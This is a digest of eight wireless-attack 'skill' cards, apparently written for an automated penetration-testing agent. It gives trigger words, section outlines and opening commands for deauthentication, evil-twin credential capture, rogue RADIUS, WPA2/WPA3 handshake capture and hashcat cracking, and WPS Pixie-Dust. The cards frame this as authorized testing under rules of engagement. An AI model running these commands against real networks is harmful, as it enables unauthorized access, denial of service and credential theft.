# Decepticon 战术层 · wireless（8 张）

> 蒸馏自 BitterSecurity/Decepticon `skills/` 目录。每节保留触发条件、章节骨架与首条可执行命令。


## deauth-pmf
**用途**: Targeted and broadcast 802.11 deauthentication / disassociation, 802.11w/PMF posture detection, and action-frame attack variants. Reusable by wpa2-psk (handshake), wpa3-sae (downgrade), and evil-twin (roaming coercion).
**触发词**: deauth, disassociation, 802.11w, PMF, MFP, management frame protection, aireplay-ng, mdk4, beacon flood, auth flood, deauth for handshake, PMF disabled finding
**章节**: Prerequisites | Step 1 — PMF state detection from beacons | Step 2 — Targeted single-client deauth (standard / stealth) | Step 3 — Broadcast deauth (posture=loud, DoS testing) | Step 4 — mdk4 beacon flood / auth flood (DoS testing) | Step 5 — Unprotected action-frame attacks (PMF optional/disabled) | Evidence | ZFP | OPSEC notes | References
```bash
# Capture beacons for the target BSSID
sudo airodump-ng -c <CHANNEL> --bssid <BSSID> -w /tmp/pmf_recon \
    --output-format pcap <mon-iface>
# 5–10 seconds is enough to collect multiple beacons.
# Decode RSN capabilities: MFPC + MFPR bits
tshark -r /tmp/pmf_recon-01.cap -Y "wlan.fc.type_subtype == 8" \
    -T fields \
    -e wlan.ssid \
    -e wlan_mgt.rsn.capabilities.mfpc \
    -e wlan_mgt.rsn.capabilities.mfpr \
```
```bash
# Alternative: iw to inspect connected interface (if you have network access)
iw dev <iface> info | grep -i pmf
# or from scan results:
iw <iface> scan | grep -A 20 "<SSID>" | grep -i "protected\|pmf\|mfp"
```
<!-- src: standard/wireless/deauth-pmf/SKILL.md · 8117B -->

## evil-twin-karma
**用途**: Evil-twin rogue AP with KARMA/Mana PNL-probe response, captive-portal credential capture, and post-association MITM for PSK/open networks. Distinct from wpa-enterprise-eap which targets 802.1X.
**触发词**: evil twin, KARMA, Mana, rogue AP, captive portal, hostapd-mana, wifiphisher, airgeddon, PNL, probe response, client coercion, PSK phishing, open network MITM
**章节**: Prerequisites | Step 1 — PNL / probe-request harvest | Step 2 — Stand up rogue AP with hostapd-mana | Step 3 — Deauth-driven roaming coercion | Step 4 — DHCP + DNS for associated clients | Step 5 — Captive portal credential capture (wifiphisher) | Step 6 — MAC-randomization defeat | Evidence | ZFP | OPSEC notes | References
```bash
# Capture probe requests (passive, no TX required)
sudo airodump-ng --output-format csv -w /tmp/probes <mon-iface>
# Probe column shows client MAC → SSID pairs
# Or use bettercap's wifi.recon
sudo bettercap -iface <mon-iface> \
    -eval "wifi.recon on; set wifi.show.sort clients desc; ticker on"
# Shows associated clients and their probe history
```
```bash
# KARMA universal: respond to ANY probe with a matching SSID.
# Mana selective: only respond to probes for SSIDs you choose
#   (lower noise, avoids responding to enterprise SSIDs that
#    require 802.1X — route those to wpa-enterprise-eap instead).
# Identify high-value targets:
# - Devices probing for open SSIDs (no PSK needed → immediate MITM)
# - Devices probing for PSK SSIDs you already know the passphrase for
# - Devices with MAC randomization disabled (OUI visible in probe SA)
```
<!-- src: standard/wireless/evil-twin-karma/SKILL.md · 8141B -->

## krack-fragattacks
**用途**: KRACK key-reinstallation (CVE-2017-13077..13082) and FragAttacks fragmentation/aggregation flaws (CVE-2020-24586..24588, CVE-2020-26139..26147) against legacy or embedded 802.11 supplicants with poor patch cadence.
**触发词**: KRACK, FragAttacks, key reinstallation, fragmentation, aggregation attack, CVE-2017-13077, CVE-2020-24586, Vanhoef test scripts, legacy supplicant, embedded Wi-Fi, IoT wireless, poor patch cadence
**章节**: Scope-viability assessment (run before any active test) | KRACK Family (CVE-2017-13077..13082) | How it works | Vanhoef krackattacks test scripts | Channel-based MITM setup for KRACK | CVE map for KRACK | FragAttacks Family (CVE-2020-24586..26147) | Flaw categories | Vanhoef fragattacks test tool | Confirming a successful attack | Per-vendor residual exposure notes | Evidence | ZFP | OPSEC notes
```bash
# 1. Identify the target supplicant / AP firmware version
# From passive beacons:
sudo airodump-ng -c <CHANNEL> --bssid <BSSID> -w /tmp/krack_recon \
    --output-format pcap <mon-iface>
tshark -r /tmp/krack_recon-01.cap -Y "wlan.fc.type_subtype == 8" \
    -T fields -e wlan.ssid -e wlan_mgt.vendor.data 2>/dev/null | head
# 2. Identify vendor/OUI from BSSID
echo "<BSSID>" | cut -d: -f1-3 | tr -d ':' | \
    grep -i -f - /usr/share/ieee-data/oui.txt 2>/dev/null || \
    curl -s "https://api.maclookup.app/v2/macs/<first_6_hex>" 2>/dev/null
```
```bash
# Clone the test framework
git clone https://github.com/vanhoej/krackattacks-scripts.git
cd krackattacks-scripts
# Install dependencies
pip3 install -r requirements.txt
sudo apt-get install -y libnl-3-dev libnl-genl-3-dev
# Build the modified hostapd
cd hostapd && cp defconfig .config && make -j4 && cd ..
# Test 4-way handshake key reinstallation (PTK-TKIP or PTK-CCMP)
# The script acts as an AP, manipulates the handshake, and confirms
```
<!-- src: standard/wireless/krack-fragattacks/SKILL.md · 10132B -->

## wireless-operator-specialist-methods
**用途**: Evidence-led wireless operator technical methods and evidence interpretation for the relevant environment.
**触发词**: wireless_operator investigation methodology technical evidence handoff
**章节**: Capture context | Protocol-specific evidence
<!-- src: standard/wireless/specialist-methods/SKILL.md · 1784B -->

## wpa-enterprise-eap
**用途**: WPA/WPA2/WPA3-Enterprise (802.1X/EAP) rogue-RADIUS evil-twin for MSCHAPv2 capture, GTC downgrade, and PEAP relay. MSCHAPv2 capture equals a NetNTLM hash — the primary wireless on-ramp to Active Directory.
**触发词**: WPA-Enterprise, WPA2-Enterprise, 802.1X, EAP, PEAP, EAP-TTLS, MSCHAPv2, eaphammer, hostapd-wpe, GTC downgrade, RADIUS, evil twin enterprise, EAP identity, rogue RADIUS, wireless AD pivot
**章节**: Prerequisites | Step 1 — EAP method recon | Step 2A — Rogue RADIUS with eaphammer (recommended) | Step 2B — hostapd-wpe (alternative, wider EAP-type support) | Step 3 — Optional: drive client association via deauth | Step 4A — Offline crack (MSCHAPv2 → NetNTLM) | Step 4B — PEAP relay (network access without cracking) | Step 5 — Hostile portal AD credential capture | Evidence | ZFP | RoE gate | OPSEC notes | References
```bash
# Passive capture of EAP Identity + EAP method negotiation
sudo airodump-ng -c <CHANNEL> --bssid <BSSID> -w /tmp/eap_recon \
    --output-format pcap <mon-iface>
# Extract EAP type from the capture
tshark -r /tmp/eap_recon-01.cap -Y "eap" \
    -T fields -e wlan.sa -e eap.identity -e eap.type 2>/dev/null | head -20
# EAP types: 25=PEAP, 21=EAP-TTLS, 13=EAP-TLS, 43=EAP-FAST, 6=GTC
```
```bash
# Check client TLS validation posture (Android / Linux common misconfiguration)
# Look for EAP-TTLS or PEAP with no CA configured — the wpa_supplicant
# "phase2" credential accepts any server cert by default on many distros.
# Detection: if client completes TLS handshake with a self-signed cert
# on your rogue AP → validation not enforced → capture succeeds.
```
<!-- src: standard/wireless/wpa-enterprise-eap/SKILL.md · 8420B -->

## wpa2-psk
**用途**: WPA/WPA2-PSK handshake capture via targeted deauth + PMKID (no deauth required) + offline hashcat cracking. The most common consumer/SMB encryption mode in 2026.
**触发词**: WPA2-PSK, WPA-PSK, PMKID, PSK crack, four-way handshake, hcxdumptool, aircrack-ng, hashcat 22000
**章节**: Prerequisites | Path A: PMKID (preferred, OPSEC-quiet) | Path B: four-way handshake (needs a client + deauth) | Vendor PSK generators | Evidence | ZFP | OPSEC notes | References
```bash
# 1. Channel-hop and capture PMKIDs from any AP that responds.
sudo hcxdumptool -i <mon-iface> --enable_status=1 -w /tmp/pmkid.pcapng \
    --filterlist_ap=<bssid_list.txt> --filtermode=2
# 2. Wait ~60-120s. Stop with Ctrl+C.
# 3. Extract hashes in hashcat 22000 format.
hcxpcapngtool -o /tmp/pmkid.hc22000 /tmp/pmkid.pcapng
# 4. Crack offline. rockyou.txt is the baseline; vendor PSK gen
#    (UPC, Sky, BT) for vendor-default networks.
hashcat -m 22000 /tmp/pmkid.hc22000 /usr/share/wordlists/rockyou.txt
```
```bash
# 1. Start the capture.
sudo airodump-ng --bssid <BSSID> -c <CHANNEL> -w /tmp/cap <mon-iface>
# 2. In a separate session, send a SINGLE targeted deauth to a
#    connected client (NOT broadcast - broadcast deauth is loud
#    and only legal on the engagement's `permitted_actions`).
sudo aireplay-ng --deauth 1 -a <BSSID> -c <CLIENT_MAC> <mon-iface>
# 3. Confirm WPA handshake in airodump's header line.
# 4. Stop, convert, crack.
hcxpcapngtool -o /tmp/handshake.hc22000 /tmp/cap-01.cap
hashcat -m 22000 /tmp/handshake.hc22000 /usr/share/wordlists/rockyou.txt
```
<!-- src: standard/wireless/wpa2-psk/SKILL.md · 4555B -->

## wpa3-sae
**用途**: WPA3-SAE transition-mode downgrade (DragonShift), SSID Confusion CVE-2023-52424, Dragonblood side-channels, and SAE captive-portal credential recovery against WPA3-Personal networks.
**触发词**: WPA3, SAE, Dragonblood, transition mode downgrade, SSID confusion, dragonshift, MFP, WPA3-Personal, SAE handshake, simultaneous authentication of equals
**章节**: Prerequisites | Path A — Transition-mode downgrade (DragonShift) | Path B — SSID Confusion (CVE-2023-52424) | Path C — Dragonblood side-channels (legacy/embedded only) | Path D — SAE captive-portal social-engineering recovery | Evidence | ZFP | OPSEC notes | References
```bash
# 1. Passive recon — confirm transition mode + PMF state
sudo airodump-ng --write-interval 1 -w /tmp/wpa3_recon --output-format csv,pcap \
    -c <CHANNEL> --bssid <BSSID> <mon-iface>
# 2. Decode RSN capabilities from beacon to read MFPC/MFPR
tshark -r /tmp/wpa3_recon-01.cap -Y "wlan.fc.type_subtype == 8" \
    -T fields \
    -e wlan.ssid \
    -e wlan_mgt.rsn.capabilities.mfpc \
    -e wlan_mgt.rsn.capabilities.mfpr 2>/dev/null | head -5
# Expected output for downgrade-viable target:
```
```bash
# 3. Coerce client onto the WPA2 PSK leg
#    Send targeted deauth to a connected client (requires
#    permitted_actions: deauth_for_handshake_capture in RoE).
sudo aireplay-ng --deauth 1 -a <BSSID> -c <CLIENT_MAC> <mon-iface>
# 4. Client reconnects choosing WPA2 PSK AKM (no SAE preference).
#    Capture the resulting 4-way handshake / PMKID from airodump.
hcxpcapngtool -o /tmp/downgrade.hc22000 /tmp/wpa3_recon-01.cap
# 5. Crack with hashcat exactly as wpa2-psk skill.
hashcat -m 22000 /tmp/downgrade.hc22000 /usr/share/wordlists/rockyou.txt
```
<!-- src: standard/wireless/wpa3-sae/SKILL.md · 8942B -->

## wps-pixie-dust
**用途**: WPS Pixie-Dust offline nonce attack (reaver -K / pixiewps) and fallback online PIN brute (bully) to recover the AP's WPA PSK without capturing a handshake.
**触发词**: WPS, Pixie Dust, reaver, bully, pixiewps, WPS PIN, wash, WPS enabled, WPS locked, SOHO router, legacy AP
**章节**: Prerequisites | Step 1 — Enumerate WPS-enabled APs | Step 2 — Pixie-Dust (preferred, OPSEC-quiet) | Step 3 — Fallback online PIN brute (posture=loud only) | Step 4 — On PIN recovery | Evidence | ZFP | OPSEC notes | References
```bash
# Scan for WPS-enabled APs on all channels
sudo wash -i <mon-iface> --ignore-fcs 2>/dev/null
# Key columns in wash output:
# BSSID | Ch | dBm | WPS | Lck | Vendor | ESSID
# WPS = WPS version (1.0 / 2.0)
# Lck = WPS Locked (Yes/No) — locked APs resist online brute;
#       Pixie-Dust may still work if the nonce is weak.
# Targeted scan on a single channel
sudo wash -i <mon-iface> -c <CHANNEL> --ignore-fcs 2>/dev/null
```
```bash
# Pixie-Dust with reaver (-K 1 enables pixiewps mode)
sudo reaver -i <mon-iface> -b <BSSID> -c <CHANNEL> \
    -K 1 -vv -N
# -K 1   : enable Pixie-Dust (pixiewps)
# -vv    : verbose output showing nonces and PIN
# -N     : do not send NACK (reduces retransmissions)
# Successful output looks like:
# [+] WPS PIN: '12345670'
# [+] WPA PSK: 'SuperSecretPass99'
# [+] AP SSID: 'TargetSSID'
```
<!-- src: standard/wireless/wps-pixie-dust/SKILL.md · 6252B -->